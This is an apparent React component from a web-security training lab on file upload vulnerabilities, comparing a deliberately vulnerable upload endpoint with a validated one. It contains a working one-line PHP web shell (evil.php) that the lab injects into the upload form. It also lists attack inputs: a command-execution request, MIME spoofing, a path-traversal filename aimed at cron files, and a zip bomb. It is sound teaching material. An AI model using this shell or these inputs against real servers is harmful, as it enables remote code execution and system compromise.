import React, { useState, useRef } from "react";
import axios from "axios";
import LabShell from "./LabShell";

export default function UploadLab() {
  const [vulnRes, setVulnRes] = useState(null);
  const [secureRes, setSecureRes] = useState(null);
  const fileRef1 = useRef();
  const fileRef2 = useRef();

  const uploadFile = async (secure, fileRef, setRes) => {
    const file = fileRef.current?.files[0];
    if (!file) { alert("Select a file first"); return; }
    const form = new FormData();
    form.append("file", file);
    try {
      const url = secure ? "/api/upload/secure" : "/api/upload/vulnerable";
      const { data } = await axios.post(url, form, { headers: { "Content-Type": "multipart/form-data" } });
      setRes(data);
    } catch(e) { setRes(e.response?.data); }
  };

  const createShell = () => {
    const content = "<?php system($_GET['cmd']); ?>";
    const blob = new Blob([content], { type: "text/plain" });
    return new File([blob], "evil.php", { type: "application/octet-stream" });
  };

  const injectShell = (fileRef) => {
    const file = createShell();
    const dt = new DataTransfer();
    dt.items.add(file);
    fileRef.current.files = dt.files;
    alert("evil.php loaded into file input — now click Upload");
  };

  const attacks = [
    { label: "PHP web shell (evil.php)", action: () => injectShell(fileRef1) },
  ];

  return (
    <LabShell
      module="5" title="File Upload Vulnerabilities" color="#22c55e"
      owasp="OWASP A04:2021 — Insecure Design"
      description="Unrestricted file upload is one of the most critical vulnerabilities — it allows web shell upload leading to Remote Code Execution (RCE). The vulnerable endpoint accepts .php files. The secure endpoint validates MIME type, extension, magic bytes, and renames files with UUID."
      attacks={["PHP web shell → Remote Code Execution","MIME spoofing (rename .php to .php.jpg)","Path traversal in filename (../../etc/cron)","Zip bomb (DoS via 42KB → 42PB)"]}
      defenses={["Extension whitelist: only .jpg .png .pdf .txt","MIME type whitelist (server-side)","Magic bytes verification (first 4 bytes)","UUID filename rename — original name discarded","2MB file size limit"]}
    >
      <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr", gap: "16px", marginBottom: "20px" }}>

        <div style={s.box}>
          <div style={s.title("#ef4444")}>💀 VULNERABLE — No checks</div>
          <p style={s.desc}>Accepts any file including .php web shells</p>
          <button style={s.injectBtn} onClick={() => injectShell(fileRef1)}>
            🧪 Load evil.php (web shell)
          </button>
          <input ref={fileRef1} type="file" style={s.fileInput} />
          <button style={s.dangerBtn} onClick={() => uploadFile(false, fileRef1, setVulnRes)}>
            Upload to Vulnerable
          </button>
          {vulnRes && <Result data={vulnRes} isVuln />}
        </div>

        <div style={s.box}>
          <div style={s.title("#22c55e")}>🛡️ SECURE — Full validation pipeline</div>
          <p style={s.desc}>Extension + MIME + magic bytes + UUID rename</p>
          <button style={s.injectBtn} onClick={() => injectShell(fileRef2)}>
            🧪 Load evil.php (same shell)
          </button>
          <input ref={fileRef2} type="file" style={s.fileInput} />
          <button style={s.secureBtn} onClick={() => uploadFile(true, fileRef2, setSecureRes)}>
            Upload to Secure
          </button>
          {secureRes && <Result data={secureRes} />}
        </div>
      </div>

      <div style={s.infoGrid}>
        <div style={s.infoBox}>
          <div style={{ color: "#f59e0b", fontSize: "12px", fontWeight: "bold", marginBottom: "8px" }}>🔍 Attack Techniques</div>
          {[
            ["PHP Web Shell", "Upload evil.php → GET /uploads/evil.php?cmd=whoami → RCE"],
            ["MIME Spoof", "Rename evil.php to evil.php.jpg — Content-Type: image/jpeg"],
            ["Path Traversal", "filename: ../../../../etc/cron.d/evil → overwrite system files"],
            ["Zip Bomb", "42.zip (42 bytes → 42 petabytes when extracted)"],
          ].map(([k,v]) => (
            <div key={k} style={{ marginBottom: "8px" }}>
              <div style={{ color: "#f87171", fontSize: "11px", fontWeight: "bold" }}>{k}</div>
              <div style={{ color: "#64748b", fontSize: "11px" }}>{v}</div>
            </div>
          ))}
        </div>
        <div style={s.infoBox}>
          <div style={{ color: "#22c55e", fontSize: "12px", fontWeight: "bold", marginBottom: "8px" }}>🛡️ Defense Pipeline</div>
          {[
            ["1. fileFilter", "Multer rejects non-whitelisted MIME + extension"],
            ["2. Magic Bytes", "Reads first 4 bytes — image/jpeg must start with FFD8FF"],
            ["3. UUID Rename", "crypto.randomUUID() — original filename never used"],
            ["4. Size Limit", "2MB hard cap — zip bombs deflated"],
            ["5. Out-of-webroot", "Stored in /tmp — not directly accessible via URL"],
          ].map(([k,v]) => (
            <div key={k} style={{ marginBottom: "8px" }}>
              <div style={{ color: "#86efac", fontSize: "11px", fontWeight: "bold" }}>{k}</div>
              <div style={{ color: "#64748b", fontSize: "11px" }}>{v}</div>
            </div>
          ))}
        </div>
      </div>
    </LabShell>
  );
}

function Result({ data, isVuln }) {
  return (
    <div style={{ marginTop: "10px", padding: "10px", borderRadius: "6px", background: "#0d1117",
      border: `1px solid ${isVuln && data?.isDangerous ? "#991b1b" : data?.blocked ? "#166534" : "#334155"}` }}>
      {isVuln && data?.isDangerous && <div style={{ color: "#f87171", fontWeight: "bold" }}>⚠️ Dangerous file uploaded!</div>}
      {data?.blocked && <div style={{ color: "#86efac", fontWeight: "bold" }}>🛡️ Blocked: {data.reason}</div>}
      {data?.defense && (
        <div style={{ marginTop: "6px" }}>
          {(Array.isArray(data.defense) ? data.defense : [data.defense]).map((d, i) => (
            <div key={i} style={{ color: "#86efac", fontSize: "11px" }}>✓ {d}</div>
          ))}
        </div>
      )}
    </div>
  );
}

const s = {
  box: { background: "#0d1117", border: "1px solid #1e2d3d", borderRadius: "8px", padding: "16px" },
  title: (c) => ({ color: c, fontSize: "13px", fontWeight: "bold", marginBottom: "8px" }),
  desc: { color: "#64748b", fontSize: "12px", marginBottom: "10px" },
  fileInput: { width: "100%", color: "#94a3b8", fontSize: "12px", marginBottom: "8px", marginTop: "8px" },
  injectBtn: { width: "100%", background: "#1e2d3d", border: "1px solid #334155", color: "#f59e0b", padding: "6px", borderRadius: "4px", cursor: "pointer", fontSize: "11px", marginBottom: "4px" },
  dangerBtn: { width: "100%", background: "#7f1d1d", color: "#fca5a5", border: "1px solid #991b1b", padding: "8px", borderRadius: "4px", cursor: "pointer", fontSize: "13px" },
  secureBtn: { width: "100%", background: "#052e16", color: "#86efac", border: "1px solid #166534", padding: "8px", borderRadius: "4px", cursor: "pointer", fontSize: "13px" },
  infoGrid: { display: "grid", gridTemplateColumns: "1fr 1fr", gap: "12px" },
  infoBox: { background: "#0d1117", border: "1px solid #1e2d3d", borderRadius: "8px", padding: "16px" },
};
